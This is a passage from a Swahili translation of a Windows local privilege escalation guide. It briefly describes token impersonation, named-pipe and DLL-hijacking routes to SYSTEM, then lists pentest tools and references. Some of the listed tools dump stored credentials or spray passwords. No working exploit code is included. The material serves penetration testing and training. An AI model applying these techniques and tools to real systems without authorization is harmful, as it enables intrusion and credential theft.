### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Uadilifu wa Juu + haki ya SeImpersonate hadi Mfumo

**Unaweza** [**kupata msimbo hapa**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Kutoka SeDebug + SeImpersonate hadi haki za Tokeni Kamili

Ikiwa una haki hizo za tokeni (huenda utazipata katika mchakato ambao tayari una Uadilifu wa Juu), utaweza **kufungua karibu mchakato wowote** (isipokuwa michakato iliyolindwa) kwa kutumia haki ya SeDebug, **kunakili tokeni** ya mchakato huo, na kuunda **mchakato wowote kwa kutumia tokeni hiyo**.\
Kwa kawaida, mbinu hii hutumiwa kwa **kuchagua mchakato wowote unaoendeshwa kama SYSTEM wenye haki zote za tokeni** (_ndiyo, unaweza kupata michakato ya SYSTEM isiyo na haki zote za tokeni_).\
**Unaweza kupata** [**mfano wa msimbo unaotekeleza mbinu iliyopendekezwa hapa**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Mabomba Yaliyotajwa**

Mbinu hii hutumiwa na meterpreter kupata haki za juu katika `getsystem`. Mbinu hii inahusisha **kuunda bomba, kisha kuunda au kutumia vibaya huduma ili kuandika kwenye bomba hilo**. Kisha, **seva** iliyounda bomba kwa kutumia ruhusa ya **`SeImpersonate`** itaweza **kujifanya kuwa tokeni** ya mteja wa bomba (huduma), na kupata ruhusa za SYSTEM.\
Ukitaka [**kujifunza zaidi kuhusu mabomba yaliyotajwa, soma hapa**](#named-pipe-client-impersonation).\
Ukitaka kusoma mfano wa [**jinsi ya kutoka kwenye uadilifu wa juu hadi System kwa kutumia mabomba yaliyotajwa, soma hapa**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>Utekaji wa DLL

Ukifanikiwa **kuteka DLL** ambayo **inapakiwa** na **mchakato** unaoendeshwa kama **SYSTEM** , utaweza kutekeleza msimbo wowote kwa kutumia ruhusa hizo. Kwa hiyo, utekaji wa DLL pia ni muhimu kwa aina hii ya upandishaji wa ruhusa; zaidi ya hayo, ni **rahisi zaidi kufanikisha kutoka kwa mchakato wenye uadilifu wa juu** , kwa kuwa utakuwa na **ruhusa za kuandika** kwenye folda zinazotumiwa kupakia DLL.\
**Unaweza** [**kujifunza zaidi kuhusu utekaji nyara wa DLL hapa**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Kuanzia kwa Administrator au Network Service hadi System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>Kuanzia LOCAL SERVICE au NETWORK SERVICE hadi ruhusa kamili

**Soma:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>Msaada zaidi

[Mafaili-tendaji tuli ya impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Zana muhimu

**Zana bora ya kutafuta njia za upandishaji wa ruhusa za ndani kwenye Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Hukagua usanidi usio sahihi na faili nyeti (**[**angalia hapa**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Imepatikana.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Angalia baadhi ya usanidi usio sahihi unaowezekana na ukusanye maelezo (**[**angalia hapa**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Hukagua usanidi usio sahihi**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- Hutoa taarifa za vipindi vilivyohifadhiwa vya PuTTY, WinSCP, SuperPuTTY, FileZilla na RDP. Tumia -Thorough ndani ya mfumo wa ndani.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Hutoa vitambulisho vya kuingia kutoka kwa Kidhibiti cha Vitambulisho. Imepatikana.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- Nyunyizia nywila zilizokusanywa kwenye kikoa**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh ni zana ya PowerShell ya kuiga ADIDNS/LLMNR/mDNS na kufanya mashambulizi ya mtu-katikati.**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Uchanganuzi wa msingi wa Windows kwa ajili ya kupandisha marupurupu**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- Tafuta udhaifu unaojulikana wa kupandisha marupurupu (HAIPENDEKEZWI tena; badala yake tumia Watson)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- Ukaguzi wa ndani **(Inahitaji haki za Msimamizi)**

**Inatekeleza**

[**Watson**](https://github.com/rasta-mouse/Watson) -- Tafuta udhaifu unaojulikana wa kupandisha marupurupu (inahitaji kutengenezwa kwa VisualStudio) ([**iliyokusanywa mapema**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- Huchunguza mashine mwenyeji kutafuta mipangilio isiyo sahihi (ni zana zaidi ya kukusanya taarifa kuliko ya kuongeza marupurupu) (inahitaji kukompailiwa) ([**iliyokompailiwa mapema**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt))\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- Hutoa vitambulisho vya kuingia kutoka programu nyingi (exe iliyokusanywa mapema kwenye GitHub)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- Toleo la PowerUp lililohamishiwa C#**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- Angalia usanidi usio sahihi (programu inayotekelezeka iliyokusanywa mapema kwenye GitHub). Haipendekezwi. Haifanyi kazi vizuri katika Win10.\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- Angalia usanidi usio sahihi unaowezekana (exe kutoka Python). Haipendekezwi. Haifanyi kazi vizuri katika Win10.

**Popo**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- Zana iliyoundwa kwa kutegemea chapisho hili (haihitaji accesschk ili kufanya kazi ipasavyo, lakini inaweza kuitumia).

**Ya ndani**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- Husoma matokeo ya **systeminfo** na kupendekeza matumizi ya udhaifu yanayofanya kazi (Python ya ndani)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- Husoma matokeo ya **systeminfo** na kupendekeza matumizi ya udhaifu yanayofanya kazi (Python ya ndani)

**Meterpreter**

_multi/recon/local_exploit_suggestor_

Unapaswa kutengeneza mradi kwa kutumia toleo sahihi la .NET ([tazama hapa](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)). Ili kuona toleo la .NET lililosakinishwa kwenye mfumo mwenyeji wa mlengwa, unaweza kufanya hivi:

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Misingi ya Kupandisha Marupurupu katika Windows](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [Kupandisha marupurupu kwa kutumia vibali dhaifu vya folda](http://www.greyhathacker.net/?p=738)
- [3] [Kupandisha Marupurupu katika Windows - kijikaratasi cha marejeo](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop - Warsha ya Kuinua Haki za Ufikiaji za Ndani kwenye Windows / Linux](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 - Mashambulizi ya Windows: AT ndiyo mtindo mpya (Rob Fuller & Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [Kuinua Haki za Ufikiaji - Windows - Mwongozo Kamili wa OSCP](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows - Kuinua Haki za Ufikiaji - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Mwongozo wa Kuinua Haki za Ufikiaji kwenye Windows](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Orodha hakiki ya Kuinua Haki za Ufikiaji kwenye Windows](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Kuinua Haki za Ufikiaji kwenye Windows](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [Mbinu za Kuinua Haki za Ufikiaji kwenye Windows kwa Wataalamu wa Majaribio ya Udukuzi](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo: Ulaghai wa hadaa kwa kutumia makro ya Word VBA kupitia SMTP → kusimbua nenosiri la hMailServer → kutumia Veeam CVE-2023-27532 kufikia SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper: Kuvuja kwa data ya format-string + BOF ya stack → ROP ya VirtualAlloc (RCE) na wizi wa tokeni ya kernel](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Utafiti wa Check Point – Kumfuatilia Silver Fox: Mchezo wa Paka na Panya katika Vivuli vya Kernel](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – Udhaifu wa Mfumo wa Faili wenye Haki za Juu Uliopo kwenye Mfumo wa SCADA](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [Zana za Kujaribu Viungo vya Alama – matumizi ya CreateSymlink](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [Kiungo cha Zamani. Kutumia Vibaya Viungo vya Alama kwenye Windows](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [Pumzika kwa amani, RegPwn – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
- [19] [BOF ya RegPwn (toleo la BOF la Cobalt Strike)](https://github.com/Flangvik/RegPwnBOF)
- [20] [ZDI - Node.js Trust Falls: Utatuzi Hatari wa Moduli kwenye Windows](https://www.thezdi.com/blog/2026/4/8/nodejs-trust-falls-dangerous-module-resolution-on-windows)
- [21] [Moduli za Node.js: kupakia kutoka kwenye folda za `node_modules`](https://nodejs.org/api/modules.html#loading-from-node_modules-folders)
- [22] [npm package.json: `optionalDependencies`](https://docs.npmjs.com/cli/v11/configuring-npm/package-json#optionaldependencies)
- [23] [Kifuatiliaji cha Michakato (Procmon)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [24] [Trail of Bits - Changamoto za orodha hakiki ya C/C++, zimetatuliwa](https://blog.trailofbits.com/2026/05/05/c/c-checklist-challenges-solved/)
- [25] [Microsoft Learn - Kazi ya RtlQueryRegistryValues](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-rtlqueryregistryvalues)
- [26] [Matunzio ya PowerShell - NtObjectManager](https://www.powershellgallery.com/packages/NtObjectManager/2.0.1)
- [27] [eneo la usalama - CVE-2026-36213](https://github.com/sec-zone/CVE-2026-36213)
- [28] [sec-zone - Kuteka nyara faili bainari za huduma](https://github.com/sec-zone/Hijack-service-binaries)
- [29] [Pwn2Own na Microslop: Kuunganisha CLDFLT na Masharti ya Mbio za Kernel ya DirectX kwa LPE ya Windows](https://dungnm.hashnode.dev/pwn2own-with-microslop)
- [30] [Ring moja ya I/O ya Kutawala Zote: Primitive kamili ya Exploit ya Kusoma/Kuandika kwenye Windows 11](https://windows-internals.com/one-i-o-ring-to-rule-them-all-a-full-read-write-exploit-primitive-on-windows-11/)
- [31] [Matumizi Mabaya ya Ufutaji wa Faili Holela ili Kuongeza Haki na Mbinu Nyingine Bora](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)
- [32] [thezdi/PoC - Msimbo wa exploit wa FilesystemEoPs](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)
- [33] [GoSecure – Mashambulizi ya WSUS Sehemu ya 2: CVE-2020-1013, Udhaifu wa Siku Moja wa Kuongeza Haki za Ndani kwenye Windows 10](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)
- [34] [Windows 7: Kuchunguza Kidhibiti cha Vitambulisho na Windows Vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)
- [35] [jas502n - PoC ya CVE-2019-1388](https://github.com/jas502n/CVE-2019-1388)
- [36] [research.nccgroup.com - Uwakilishaji Uliozuiliwa Unaotegemea Rasilimali wa Kerberos: Picha Inapobadilika na Kusababisha Kuongezeka kwa Haki](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation)
- [37] [blog.ropnop.com - Kutoa Funguo za Kibinafsi za SSH kutoka kwa Wakala wa SSH wa Windows 10](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent)
- [38] [SpecterOps – Kubadilisha Seva za Usasishaji za Biashara kuwa Viwanda vya Backdoor (0_o) – Sehemu ya 1](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-1/)
- [39] [SpecterOps – Kubadilisha Seva za Usasishaji za Biashara kuwa Viwanda vya Backdoor (0_o) – Sehemu ya 2](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-2/)
- [40] [bagelByt3s – NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious)
- [41] [Exodus Intelligence - Kuongeza Haki kupitia Kufuta Folda ya Kisakinishi cha Microsoft Windows](https://blog.exodusintel.com/2026/07/06/microsoft-windows-installer-folder-delete-privilege-escalation/)
- [42] [Kituo cha Majibu ya Usalama cha Microsoft - CVE-2025-27727](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-27727)
- [43] [MDSec - Kumbukumbu Kamili: Kufuatilia Upya Hatua Zako Kurudi NT AUTHORITY\SYSTEM](https://www.mdsec.co.uk/2026/02/total-recall-retracing-your-steps-back-to-nt-authoritysystem/)
- [44] [NCC Group - Ushauri kuhusu kupandisha mamlaka kupitia nafasi za kumbukumbu inayoshirikiwa za Windows MIDI Services](https://nccgroup.com/research/technical-advisory-microsoft-windows-midi-service-module-escalation-of-privileges-cve-2026-62688)
- [45] [HTB: Eloquia - kubadilisha faili inayotekelezeka ya huduma ya .NET iliyofungwa](https://0xdf.gitlab.io/2026/10/17/htb-eloquia.html)
{{#include ../../banners/hacktricks-training.md}}
